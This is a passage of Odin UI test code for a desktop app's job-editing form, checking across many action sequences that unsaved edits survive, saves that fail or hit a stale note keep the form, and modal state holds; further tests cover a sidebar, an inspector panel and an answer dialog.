	Toggle_Esc, // a click on the form's Enabled toggle (no text field focused), then Esc
	Toggle_Save, // the same, then ⌘S
	Cancel,
	Keep, // Keep editing
	Discard,
	Fail_Save, // Save, and the note cannot be written
}

// What the window shows of the job form (none: form == 0).
@(private = "file")
Seq_Seen :: struct {
	form:    uiir.Node_Id,
	forms:   int, // job forms laid out
	who:     string, // its label and title: which job it edits ("Edit job|Alpha", "New job|New job")
	name:    string, // its Name as shown
	confirm: bool, // "Discard unsaved changes?" showing
	error:   bool,
}

@(private = "file")
seq_ctx: struct {
	note, new_note: string,
	text:           string, // Alpha's note as it starts
	fail:           bool, // the next Job_Save fails
}

// The bridge's runner: Job_Save writes the note text, a stand-in for core.job_note_save (which needs
// the scheduler's jobs); job_sheet_result has already refused a stale note
// (job_form_stale_note_refuses_save), and a failing save says why; set_left_tab moves the page and set_focus runs in the core; the rest
// as proof_run.
@(private = "file")
seq_run :: proc(cmd: core.Command) -> core.Result {
	#partial switch c in cmd {
	case core.Job_Save:
		if seq_ctx.fail do return core.fail("The disk is full")
		_ = os.write_entire_file(c.path != "" ? c.path : seq_ctx.new_note, transmute([]u8)c.text)
		return {ok = true, data = `{}`}
	case core.Set_Left_Tab:
		state.layout.left_tab = c.tab
		state.version += 1
	case core.Set_Focus:
		return core.run_command(c, {kind = .UI})
	}
	return proof_run(cmd)
}

// Events delivered, views synced and frames laid out until the frame shows the current tree and
// nothing waits (at least one frame).
@(private = "file")
seq_settle :: proc(t: ^testing.T, b: ^UI_Host_Bridge) {
	pr := &b.host.profiles[b.cfg.profile]
	for i in 0 ..< 6 {
		ui_bridge_drain(b)
		ui_bridge_sync_views(b, state)
		if i > 0 && len(b.pending) == 0 && b.has_shown && b.shown_gen == pr.gen do return
		proof_frame(t, b, "settle", height = SEQ_H)
	}
}

// The window: tall enough that the whole form (its Enabled toggle too) is on screen.
@(private = "file")
SEQ_H :: f32(1200)

@(private = "file")
seq_seen :: proc(b: ^UI_Host_Bridge) -> (s: Seq_Seen) {
	t := ui_bridge_tree(b)
	for i in 1 ..< u32(len(t.nodes)) {
		n := &t.nodes[i]
		if n.kind != .Dialog || uiir.str_get(t, n.key) != "form" || n.id not_in b.tree_state.items do continue
		label := uiir.str_get(t, n.sem.label)
		if label != "New job" && label != "Edit job" do continue
		s.forms += 1
		s.form = n.id
		title := proof_find(t, "title", i)
		s.who = fmt.tprintf("%s|%s", label, title != 0 ? uiir.str_get(t, t.nodes[title].text) : "")
		s.name = ""
		if name := proof_find(t, "name", i); name != 0 {
			s.name = strings.clone(uiir.str_get(t, t.nodes[name].text), context.temp_allocator)
			if f, ok := &b.tree_state.fields[t.nodes[name].id]; ok do s.name = strings.clone(tf_text(&f.field), context.temp_allocator)
		}
		s.confirm = proof_find(t, "discard", i) != 0
		s.error = proof_find(t, "error", i) != 0
	}
	return
}

// A click on key (under the node keyed under, when given); false: not on screen, or disabled.
@(private = "file")
seq_click :: proc(b: ^UI_Host_Bridge, key: string, under := "", in_form := uiir.Node_Id(0)) -> bool {
	t := ui_bridge_tree(b)
	at := u32(0)
	if in_form != 0 do at = uit_index(t, in_form)
	else if under != "" {
		at = proof_find(t, under)
		if at == 0 do return false
	}
	id := proof_id(t, key, at)
	if !seq_shown(b, id) || .Disabled in t.nodes[uit_index(t, id)].flags do return false // (a disabled one takes no press)
	proof_click(b, id) // (a field takes the press on its way down: the release is nobody's)
	return true
}

// id is on screen: its centre is in the window, and with nothing modal up what a press there hits
// is it, or in it, or what holds it (a modal takes presses outside it: they are the point).
@(private = "file")
seq_shown :: proc(b: ^UI_Host_Bridge, id: uiir.Node_Id) -> bool {
	r, laid := proof_box(b, id)
	x, y := r.x + r.z / 2, r.y + r.w / 2
	if id == 0 || !laid || x < 0 || y < 0 || x >= PROOF_W || y >= SEQ_H do return false
	if b.tree_state.top_modal != 0 do return true
	h := surface_hit(x, y)
	if h == nil do return false
	it, ok := b.tree_state.items[h.node]
	if !ok do return false
	t := ui_bridge_tree(b)
	at := uit_index(t, id)
	for p := it.index; p != 0; p = t.nodes[p].parent do if p == at do return true
	for p := at; p != 0; p = t.nodes[p].parent do if p == it.index do return true
	return false
}

@(private = "file")
seq_key :: proc(key: sapp.Keycode, mods: u32 = 0) {
	e := sapp.Event{type = .KEY_DOWN, key_code = key, modifiers = mods}
	ui_bridge_live_event(&e)
}

// The form's Enabled toggle clicked (activated through the tree when scrolled out of view).
@(private = "file")
seq_toggle :: proc(t: ^testing.T, b: ^UI_Host_Bridge, form: uiir.Node_Id) -> bool {
	if form == 0 do return false
	tree := ui_bridge_tree(b)
	id := proof_id(tree, "enabled", uit_index(tree, form))
	if id == 0 do return false
	if seq_shown(b, id) do proof_click(b, id)
	else if !proof_activate(b, id) do return false // scrolled out of view: the keyboard's way to it
	seq_settle(t, b)
	return true
}

// What a step did. idle: no input reached the window (its control is not on screen, or the window
// or the core refused it before anything ran): the sequence is the one without it.
@(private = "file")
Seq_Did :: struct {
	idle, refused, discarded, toggled, saving: bool,
}

@(private = "file")
seq_do :: proc(t: ^testing.T, b: ^UI_Host_Bridge, step: Seq_Step, seen: Seq_Seen) -> (did: Seq_Did) {
	form := seen.form
	switch step {
	case .Type:
		did.idle = form == 0 || !seq_click(b, "name", in_form = form)
		if !did.idle do proof_ev(.CHAR, ch = 'x')
	case .Row:
		did.idle = !seq_click(b, "name", "job:b")
	case .Back:
		did.idle = !seq_click(b, "back", "address")
	case .New_Button:
		did.idle = !seq_click(b, "new", "address") // (the placement's row is keyed by its component)
	case .Menu_New:
		did.idle = job_sheet_modal() // refused before anything runs (action_run)
		action_run("job_new")
		core.inbox_drain()
	case .Focus_New:
		did.refused = !core.run_command(core.Set_Focus{widget = "jobs:new"}, {kind = .UI}).ok
		did.idle = did.refused // a refused command changes nothing
	case .Project_New:
		// the sidebar's (the sessions page's): grouped by project first, as the user does
		tree := ui_bridge_tree(b)
		sidebar := proof_find(tree, "deckhand.sidebar")
		if form != 0 {
			did.idle = sidebar == 0 || !seq_click(b, "sort", "deckhand.sidebar") // the user's pointer: outside the form
			break
		}
		did.idle = true
		for key in ([]string{"sort", "group", "project_more", "job"}) {
			tree = ui_bridge_tree(b)
			at := proof_find(tree, "deckhand.sidebar")
			if (key == "sort" || key == "group") && proof_id(tree, "project_more", at) != 0 do continue
			if !proof_activate(b, proof_id(tree, key, at)) do break
			did.idle = false
			seq_settle(t, b)
		}
	case .Menu_Action:
		did.idle = job_sheet_modal()
		action_run("show_jobs")
		core.inbox_drain()
	case .Reload:
		state.settings.appearance = state.settings.appearance == .Light ? .Dark : .Light
		state.version += 1
	case .Esc:
		seq_key(.ESCAPE)
	case .Toggle_Esc:
		did.toggled = seq_toggle(t, b, form)
		seq_key(.ESCAPE)
	case .Toggle_Save:
		did.toggled = seq_toggle(t, b, form)
		seq_key(.S, sapp.MODIFIER_SUPER)
	case .Cancel:
		did.idle = form == 0 || !seq_click(b, "cancel", in_form = form)
	case .Keep:
		did.idle = form == 0 || !seq_click(b, "keep", in_form = form)
	case .Discard:
		did.idle = form == 0 || !seq_click(b, "discard", in_form = form)
		did.discarded = !did.idle
	case .Fail_Save:
		seq_ctx.fail = true
		did.idle = form == 0 || !seq_click(b, "create", in_form = form)
		did.saving = !did.idle
		seq_settle(t, b)
		seq_ctx.fail = false
	}
	seq_settle(t, b)
	return
}

// The note the form saves to holds its edits: its Name, and Enabled off when toggled an odd number
// of times (a new job's note is always enabled).
@(private = "file")
seq_saved :: proc(seen: Seq_Seen, flipped: bool) -> bool {
	edit := strings.has_prefix(seen.who, "Edit job|")
	data, err := os.read_entire_file(edit ? seq_ctx.note : seq_ctx.new_note, context.temp_allocator)
	if err != nil do return false
	text := string(data)
	return strings.contains(text, seen.name) && (!edit || strings.contains(text, "enabled: false") == flipped)
}

// Two jobs, Alpha (a) and Beta (b), their notes on disk; All jobs on screen through b; the core's
// state is the views' (as in the window). The caller keeps state, ui_bridge_live and b to restore.
@(private = "file")
seq_open :: proc(t: ^testing.T, b: ^UI_Host_Bridge, dir: string) -> bool {
	os.make_directory(fmt.tprintf("%s/jobs", dir))
	seq_ctx = {note = fmt.tprintf("%s/jobs/alpha.md", dir), new_note = fmt.tprintf("%s/jobs/new.md", dir)}
	seq_ctx.text = core.job_template("a", "Alpha", "manual", "Check the build.", "~", "2026-12-01", "none")
	note_b := fmt.tprintf("%s/jobs/beta.md", dir)
	_ = os.write_entire_file(note_b, transmute([]u8)core.job_template("b", "Beta", "manual", "Check the docs.", "~", "2026-12-01", "none"))
	s := proof_state()
	clear(&s.pending_confirmations)
	// the core runs commands here (set_focus): panes it can check (a session with none is whole)
	for &o in s.open_sessions {
		clear(&o.panes)
		clear(&o.ide.panes)
		o.focused_pane, o.ide.focused_pane = 0, 0
		for &tab in o.tabs do tab.pane = 0
	}
	s.jobs = make([dynamic]core.Job_Row, context.temp_allocator)
	append(&s.jobs, core.Job_Row{id = "a", name = "Alpha", path = seq_ctx.note, schedule = "manual", enabled = true, folder = "/tmp/deckhand"},
		core.Job_Row{id = "b", name = "Beta", path = note_b, schedule = "manual", enabled = true, folder = "/tmp/deckhand"})
	s.layout.left_tab = .All_Jobs
	state^ = s
	if !testing.expectf(t, ui_bridge_init(b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = seq_run}), "loads: %v", b.host.diags[:]) do return false
	ui_bridge_live = b
	seq_settle(t, b)
	return true
}

// Back to the page with Alpha's form open, as the user gets there: whatever form shows closes
// (Cancel, Discard), Alpha is picked in the list, its Edit pressed; dirty: a character typed.
@(private = "file")
seq_reset :: proc(t: ^testing.T, b: ^UI_Host_Bridge, dirty: bool) -> (Seq_Seen, bool) {
	for _ in 0 ..< 3 {
		seen := seq_seen(b)
		if seen.form == 0 do break
		seq_click(b, seen.confirm ? "discard" : "cancel", in_form = seen.form)
		seq_settle(t, b)
	}
	if !testing.expect(t, seq_seen(b).form == 0, "Cancel and Discard close the form") do return {}, false
	_ = os.write_entire_file(seq_ctx.note, transmute([]u8)seq_ctx.text)
	os.remove(seq_ctx.new_note)
	if state.focus_widget != "" || state.layout.left_tab != .All_Jobs {
		if state.focus_widget != "" do core.run_command(core.Set_Focus{}, {kind = .UI})
		state.layout.left_tab = .All_Jobs
		state.version += 1
		seq_settle(t, b)
	}
	if proof_find(ui_bridge_tree(b), "job_details:a") == 0 {
		seq_click(b, "name", "job:a")
		seq_settle(t, b)
	}
	seq_click(b, "edit_form", "panel")
	seq_settle(t, b)
	seen := seq_seen(b)
	if !testing.expectf(t, seen.who == "Edit job|Alpha" && seen.name == "Alpha", "Edit opens Alpha's form: %v", seen) do return {}, false
	if dirty {
		seq_do(t, b, .Type, seen)
		seen = seq_seen(b)
	}
	return seen, true
}

// All jobs' form is a modal drawn in place of the job's details (no scrim). Every sequence of three
// of the user's actions around it (Seq_Step), from a clean form (the _clean tests) and from one with
// unsaved changes (_dirty), each walk in SEQ_PARTS parts:
// after each step the edits are never lost (the same job's form shows them, or its note holds them,
// or the user chose Discard), the window holds quit and new forms exactly while the form shown has
// unsaved changes, at most one job form shows and it is the front modal, and the job selected in
// the list only changes by a press on it with no form open.
@(test)
job_form_in_place_sequences_clean_1 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 0)}

@(test)
job_form_in_place_sequences_clean_2 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 1)}

@(test)
job_form_in_place_sequences_clean_3 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 2)}

@(test)
job_form_in_place_sequences_clean_4 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 3)}

@(test)
job_form_in_place_sequences_clean_5 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 4)}

@(test)
job_form_in_place_sequences_clean_6 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 5)}

@(test)
job_form_in_place_sequences_clean_7 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 6)}

@(test)
job_form_in_place_sequences_clean_8 :: proc(t: ^testing.T) {seq_walk(t, dirty = false, part = 7)}

@(test)
job_form_in_place_sequences_dirty_1 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 0)}

@(test)
job_form_in_place_sequences_dirty_2 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 1)}

@(test)
job_form_in_place_sequences_dirty_3 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 2)}

@(test)
job_form_in_place_sequences_dirty_4 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 3)}

@(test)
job_form_in_place_sequences_dirty_5 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 4)}

@(test)
job_form_in_place_sequences_dirty_6 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 5)}

@(test)
job_form_in_place_sequences_dirty_7 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 6)}

@(test)
job_form_in_place_sequences_dirty_8 :: proc(t: ^testing.T) {seq_walk(t, dirty = true, part = 7)}

// The walk in SEQ_PARTS processes, by the sequence's middle step (a prefix's sequences stay
// together): each part pairs a middle step that leads somewhere (a prompt, a save, a reload, the
// form closed) with one that is mostly refused or reaches nothing, so each part on its own reaches
// every step and every kind of outcome; the pairs balance the parts' times (Reload is the slowest).
@(private = "file")
SEQ_PARTS :: 8
@(private = "file")
SEQ_MIDDLE := [SEQ_PARTS][2]Seq_Step {
	{.Row, .Type},
	{.Back, .Fail_Save},
	{.New_Button, .Menu_Action},
	{.Project_New, .Discard},
	{.Reload, .Menu_New},
	{.Esc, .Focus_New},
	{.Toggle_Esc, .Keep},
	{.Cancel, .Toggle_Save},
}

@(private = "file")
seq_walk :: proc(t: ^testing.T, dirty: bool, part: int) {
	context.allocator = runtime.heap_allocator()
	if !proof_setup(t) do return
	dir := proof_data_dir("jobseq")
	defer proof_rm(dir)
	old := state^
	defer state^ = old
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	prev := ui_bridge_live
	defer ui_bridge_live = prev
	defer toast_clear()
	if !seq_open(t, &b, dir) do return

	DEPTH :: 3
	n_steps := len(Seq_Step)
	total := 1
	for _ in 0 ..< DEPTH do total *= n_steps
	total /= SEQ_PARTS // this part's
	parts: [Seq_Step]int // the parts' middle steps: each step in exactly one
	for pair in SEQ_MIDDLE do for st in pair do parts[st] += 1
	for n, st in parts do if !testing.expectf(t, n == 1, "%v is the middle step of %d parts (want 1)", st, n) do return
	prompts, refusals, reloads_kept, saves, fails_kept, outside_closed, discards, ran, same_as_shorter, resumed := 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
	reached: [Seq_Step]int // steps that reached the window
	started := time.tick_now()
	run: {
		// a step that reached nothing (Seq_Did.idle) after this prefix: every sequence that starts
		// with it is one without that step (the last step varies fastest: they come together)
		dead: [DEPTH]Seq_Step
		dead_len := 0
		// the same rule for a last step that reached nothing: the window is where the prefix before
		// it left it, so the next sequence with that prefix goes on from here (no reset and replay)
		Seq_Path :: struct {
			seen:               Seq_Seen,
			was_dirty, flipped: bool,
			selected:           string,
		}
		resume: Maybe(Seq_Path)
		resume_steps: [DEPTH - 1]Seq_Step
		next: for code in 0 ..< total * SEQ_PARTS {
			steps: [DEPTH]Seq_Step
			for &st, k in steps {
				c := code
				for _ in k + 1 ..< DEPTH do c /= n_steps
				st = Seq_Step(c % n_steps)
			}
			if steps[1] != SEQ_MIDDLE[part][0] && steps[1] != SEQ_MIDDLE[part][1] do continue
			if dead_len > 0 && slice.equal(steps[:dead_len], dead[:dead_len]) {
				same_as_shorter += 1
				continue
			}
			seen: Seq_Seen
			was_dirty, flipped, selected := dirty, false, "a"
			from := 0
			if p, ok := resume.?; ok && slice.equal(steps[:DEPTH - 1], resume_steps[:]) {
				seen, was_dirty, flipped, selected = p.seen, p.was_dirty, p.flipped, p.selected
				from = DEPTH - 1
				resumed += 1
			} else {
				opened: bool
				seen, opened = seq_reset(t, &b, dirty)
				if !opened do break run
			}
			resume = nil
			for k in from ..< DEPTH {
				step := steps[k]
				if k == DEPTH - 1 {
					copy(resume_steps[:], steps[:])
					resume = Seq_Path{seen, was_dirty, flipped, selected}
				}
				before, dirty_before := seen, was_dirty
				tab, focus := state.layout.left_tab, strings.clone(state.focus_widget, context.temp_allocator)
				did := seq_do(t, &b, step, before)
				seen = seq_seen(&b)
				if !did.idle do reached[step] += 1
				at := fmt.tprintf("from a %s form, %v (step %d)", dirty ? "dirty" : "clean", steps[:k + 1], k + 1)
				// what the window may not do while a form is open is refused before it runs
				if before.form != 0 && (step == .Focus_New || step == .Menu_New || step == .Menu_Action) {
					if !testing.expectf(t, did.idle && (step != .Focus_New || did.refused), "%s: refused", at) do break run
					refusals += 1
				}
				if did.idle {
					if !testing.expectf(t, seen == before && state.layout.left_tab == tab && state.focus_widget == focus, "%s: nothing ran, nothing changed (%v → %v)", at, before, seen) do break run
					if k < DEPTH - 1 {
						dead, dead_len = steps, k + 1
						same_as_shorter += 1
						continue next
					}
				} else if k == DEPTH - 1 {
					resume = nil // the window moved on: the next sequence starts over
				}
				if did.toggled do flipped = !flipped
				same := before.form != 0 && seen.form != 0 && seen.who == before.who
				want := step == .Type && !did.idle ? fmt.tprintf("%sx", before.name) : before.name
				kept := same && seen.name == want
				// never lost: still on screen with the same job's text, saved, or discarded
				if before.form != 0 && dirty_before {
					saved := !kept && seen.form == 0 && seq_saved({who = before.who, name = want}, flipped)
					if !(kept || saved || did.discarded) {
						note, _ := os.read_entire_file(seq_ctx.note, context.temp_allocator)
						testing.expectf(t, false, "%s: the edits went (%v → %v; %v; flipped %v; note:\n%s)", at, before, seen, did, flipped, string(note))
						break run
					}
					if saved do saves += 1
					if step == .Reload && kept do reloads_kept += 1
				}
				// a save that fails keeps the form, the edits and the reason
				if did.saving {
					if !testing.expectf(t, kept && seen.error, "%s: a failed save keeps the form and says why (%v)", at, seen) do break run
					fails_kept += 1
				}
				was_dirty = seen.form != 0 && same && (dirty_before || step == .Type || did.toggled)
				if seen.form == 0 do flipped = false
				if seen.confirm && !before.confirm do prompts += 1
				if did.discarded do discards += 1
				outside := step == .Row || step == .Back || step == .New_Button || step == .Project_New
				if outside && before.form != 0 && !dirty_before && seen.form == 0 do outside_closed += 1
				if step == .Row && before.form == 0 do selected = "b"
				// the window's view of it: modal while it shows, holding quit while it has changes
				ok := seen.forms <= 1 && job_sheet_modal() == (seen.form != 0) && job_sheet_modal(dirty_only = true) == was_dirty &&
				      (seen.form == 0 || b.tree_state.top_modal == seen.form)
				if !ok {
					testing.expectf(t, false, "%s: %v; %d forms, top modal %v, job_sheet_modal %v, with changes %v (want %v)", at, seen, seen.forms, b.tree_state.top_modal,
						job_sheet_modal(), job_sheet_modal(dirty_only = true), was_dirty)
					break run
				}
				if seen.form == 0 && state.layout.left_tab == .All_Jobs {
					if !testing.expectf(t, proof_find(ui_bridge_tree(&b), fmt.tprintf("job_details:%s", selected)) != 0, "%s: %s's details, the job picked", at, selected) do break run
				}
			}
			ran += 1
		}
	}
	fmt.printfln("job form sequences from a %s form, part %d of %d: %d ran (%d going on from the last one's prefix) and %d the same as a shorter one, of %d, in %v; prompts %d, refusals %d, reloads kept %d, saves %d, failed saves kept %d, outside presses closed %d, discards %d",
		dirty ? "dirty" : "clean", part + 1, SEQ_PARTS, ran, resumed, same_as_shorter, total, time.tick_since(started), prompts, refusals, reloads_kept, saves, fails_kept, outside_closed, discards)
	testing.expect(t, ran + same_as_shorter == total, "every sequence ran, or one without a step that reached nothing")
	// (from a dirty form, a clean one to press outside of takes a save, then New job: only the part
	// whose middle step is New_Button gets there)
	outside_reachable := !dirty || SEQ_MIDDLE[part][0] == .New_Button || SEQ_MIDDLE[part][1] == .New_Button
	testing.expect(t, prompts > 0 && refusals > 0 && reloads_kept > 0 && saves > 0 && fails_kept > 0 && (outside_closed > 0 || !outside_reachable) && discards > 0 && resumed > 0, "every kind of outcome happened")
	for n, step in reached do testing.expectf(t, n > 0, "%v reached the window (%v)", step, reached)
}

// A note changed on disk while its form has unsaved changes (a run's Recent runs, another editor):
// Save is refused with the stale message, the form keeps the edits, the note keeps the other change.
@(test)
job_form_stale_note_refuses_save :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator()
	if !proof_setup(t) do return
	dir := proof_data_dir("jobstale")
	defer proof_rm(dir)
	old := state^
	defer state^ = old
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	prev := ui_bridge_live
	defer ui_bridge_live = prev
	defer toast_clear()
	if !seq_open(t, &b, dir) do return
	seen, opened := seq_reset(t, &b, dirty = true)
	if !testing.expect(t, opened && seen.name == "Alphax", "Alpha's form, a character typed") do return
	changed := strings.concatenate({seq_ctx.text, "- 2026-12-17 a run\n"}, context.temp_allocator)
	_ = os.write_entire_file(seq_ctx.note, transmute([]u8)changed)
	if !testing.expect(t, seq_click(&b, "create", in_form = seen.form), "Save") do return
	seq_settle(t, &b)
	after := seq_seen(&b)
	tree := ui_bridge_tree(&b)
	e := proof_find(tree, "error", uit_index(tree, after.form))
	testing.expectf(t, after.form == seen.form && after.name == "Alphax" && job_sheet_modal(dirty_only = true), "the form and its edits stay: %v", after)
	testing.expectf(t, e != 0 && uiir.str_get(tree, tree.nodes[e].text) == core.JOB_NOTE_STALE, "it says why: %q", e != 0 ? uiir.str_get(tree, tree.nodes[e].text) : "")
	data, _ := os.read_entire_file(seq_ctx.note, context.temp_allocator)
	testing.expect(t, string(data) == changed, "the note keeps the other change")
}

// While Alpha's form has unsaved changes, what would open another form or close it from outside
// is refused and changes nothing: the user's set_focus jobs:new (⌘K's New job), the job_sheet
// window request (a new form, Beta's form, close), and New job from the menu bar.
@(test)
job_form_dirty_refusals_change_nothing :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator()
	if !proof_setup(t) do return
	dir := proof_data_dir("jobrefuse")
	defer proof_rm(dir)
	old := state^
	defer state^ = old
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	prev := ui_bridge_live
	defer ui_bridge_live = prev
	defer toast_clear()
	if !seq_open(t, &b, dir) do return
	seen, opened := seq_reset(t, &b, dirty = true)
	if !testing.expect(t, opened && seen.name == "Alphax" && job_sheet_modal(dirty_only = true), "Alpha's form, a character typed") do return
	Snap :: struct {
		seen:          Seq_Seen,
		tab:           core.Left_Tab,
		focus, result: string,
	}
	snap := proc(b: ^UI_Host_Bridge) -> Snap {
		return {seq_seen(b), state.layout.left_tab, strings.clone(state.focus_widget, context.temp_allocator), strings.clone(b.result_json, context.temp_allocator)}
	}
	before := snap(&b)
	refusals := 0
	for what in ([]string{"set_focus jobs:new", "job_sheet open", "job_sheet open b", "job_sheet close", "menu job_new"}) {
		r := core.Result{ok = true}
		switch what {
		case "set_focus jobs:new": r = core.run_command(core.Set_Focus{widget = "jobs:new"}, {kind = .UI})
		case "job_sheet open":     r, _ = job_sheet_request(core.Job_Sheet{open = true})
		case "job_sheet open b":   r, _ = job_sheet_request(core.Job_Sheet{open = true, job = "b"})
		case "job_sheet close":    r, _ = job_sheet_request(core.Job_Sheet{})
		case "menu job_new":
			action_run("job_new")
			core.inbox_drain()
			r.ok = false // (action_run says nothing: what it changed says)
		}
		ok := r.ok
		seq_settle(t, &b)
		after := snap(&b)
		if testing.expectf(t, !ok && after == before, "%s: refused (%v), nothing changed: %v → %v", what, !ok, before, after) do refusals += 1
	}
	testing.expect_value(t, refusals, 5)
	data, _ := os.read_entire_file(seq_ctx.note, context.temp_allocator)
	testing.expect(t, string(data) == seq_ctx.text, "the note is as it was")
}

@(test)
job_form_sidebar_placement :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("jobproject")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	old := state^
	defer state^ = old
	state^ = s
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, state, dir) do return
	prev := ui_bridge_live
	defer ui_bridge_live = prev
	ui_bridge_live = &b
	for k in ([]string{"sort", "group", "project_more", "job"}) {
		tree := ui_bridge_tree(&b)
		if !testing.expectf(t, proof_activate(&b, proof_id(tree, k, proof_find(tree, "deckhand.sidebar"))), "sidebar %s", k) do return
		proof_frame(t, &b, k)
		proof_frame(t, &b, k)
	}
	tree := ui_bridge_tree(&b)
	form := proof_find(tree, "form", proof_find(tree, "deckhand.job_sheet"))
	if !testing.expect(t, form != 0 && state.focus_widget != "picker", "real sidebar placement, no picker focus") do return
	for key in ([]string{"name", "prompt"}) {
		ui_tree_focus(&b.tree_state, proof_id(ui_bridge_tree(&b), key, form))
		testing.expect(t, proof_ev(.CHAR, ch = 'X'))
		proof_frame(t, &b, key)
		ui_bridge_drain(&b)
		proof_frame(t, &b, key)
	}
	testing.expect(t, proof_activate(&b, proof_id(ui_bridge_tree(&b), "create", form)))
	testing.expectf(t, proof_ran("job_save") == 1, "sidebar created a job: %s %v", b.result_json, b.host.diags[:])
}

// The Background shells heading must remain a live click target after returning
// from a shell to its agent, even with tasks and Crew above it (panels scene).
@(test)
inspector_background_shells_fold :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("inspector-fold")
	defer proof_rm(dir)
	s := proof_state()
	s.pending_confirmations = nil
	pi := &s.open_sessions[1].tabs[0]
	pi.panels = make([dynamic]core.Panel, context.temp_allocator)
	counts := [3]int{5, 3, 4}
	for id, i in ([]string{"todos", "subagents", "shells"}) {
		rows := make([dynamic]core.Panel_Row, context.temp_allocator)
		append(&rows, core.Panel_Row{text = id, head = true})
		for j in 0 ..< counts[i] do append(&rows, core.Panel_Row{text = fmt.tprintf("%s %d", id, j)})
		if id == "todos" do rows[5].text = "○ A very long todo that has to be cut by pixel width so it never wraps or overflows the column"
		if id == "subagents" do for &r in rows[1:] {
			r.title, r.subtitle, r.badge = "deckhand.worker", "Add panel.set to the socket and State", "Waiting on supervisor"
		}
		append(&pi.panels, core.Panel{id = id, title = id, rows = rows})
	}
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for tab in ([]u64{9, 7}) {
		s.open_sessions[1].active_tab = tab
		s.open_sessions[1].focused_pane = tab == 7 ? 1 : 2
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "tab", width = 1400)
		proof_frame(t, &b, "settled", width = 1400)
	}
	for folded in ([]bool{true, false}) {
		tr := ui_bridge_tree(&b)
		section := proof_find(tr, "section:shells")
		if !testing.expect(t, section != 0, "the shells section") do return
		fold := proof_id(tr, "fold", section)
		box, ok := proof_box(&b, fold)
		hit := surface_hit(box.x + box.z / 2, box.y + box.w / 2)
		if !testing.expectf(t, ok && box.x + box.z <= 1400 && hit != nil && hit.node == fold, "fold %v at %v, hit %v", fold, box, hit) do return
		testing.expect(t, proof_click(&b, fold), "click the heading")
		proof_frame(t, &b, "fold", width = 1400)
		tr = ui_bridge_tree(&b)
		testing.expect_value(t, proof_find(tr, "body", proof_find(tr, "section:shells")) == 0, folded)
	}
}

// Exercise the real dialog and the same-frame edit/Esc boundary, not just
// the Lua intents after a successful Change round trip.
@(test)
attention_answer_keys :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("answerkeys")
	defer proof_rm(dir)
	s := proof_state()
	s.pending_confirmations = nil
	pi := &s.open_sessions[1].tabs[0]
	pi.action_items = make([dynamic]core.Action_Item, context.temp_allocator)
	opts := make([dynamic]core.Action_Item_Option, context.temp_allocator)
	append(&opts, core.Action_Item_Option{label = "Yes"}, core.Action_Item_Option{label = "No"})
	append(&pi.action_items, core.Action_Item{id = "q", title = "Ship?", mode = .Single, options = opts, allow_free_text = true})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	draft :: "one\ntwo\nthree\nfour\nfive\nsix\nseven\neight\nnine\nten"
	for pass in 0 ..< 2 {
		tr := ui_bridge_tree(&b)
		if !testing.expect(t, proof_activate(&b, proof_id(tr, "answer", proof_find(tr, "q:7:q")))) do return
		proof_popup(t, &b, "answer")
		tr = ui_bridge_tree(&b)
		dlg := proof_find(tr, "answer_dialog")
		if !testing.expect(t, dlg != 0) do return
		choice, response := proof_id(tr, "choice:1", dlg), proof_id(tr, "response", dlg)
		ui_tree_focus(&b.tree_state, choice)
		if pass == 0 {
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = ._2}), "2 picks the second option")
			proof_frame(t, &b, "pick")
			testing.expect(t, ui_bridge_keys_contained(), "unhandled typing stays out of the session behind Answer")
			ui_tree_focus(&b.tree_state, response)
			testing.expect(t, ui_bridge_text(&b, draft))
			proof_frame(t, &b, "paste a long reply")
			proof_frame(t, &b, "reveal the insertion point")
			caret, found := uit_box(ui_tree_elem(&b.tree_state, response, .Caret))
			view, visible := proof_box(&b, proof_id(ui_bridge_tree(&b), "reply", dlg))
			testing.expectf(t, found && visible && caret.y >= view.y && caret.y + caret.w <= view.y + view.w, "caret %v inside reply viewport %v", caret, view)
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ENTER}))
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}))
			proof_frame(t, &b, "defer")
			testing.expect_value(t, proof_ran("action_item_answer"), 0)
		} else {
			testing.expect_value(t, uiir.str_get(tr, tr.nodes[proof_find(tr, "response", dlg)].text), draft + "\n")
			testing.expect(t, .Selected in tr.nodes[proof_find(tr, "choice:2", dlg)].flags)
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .J}))
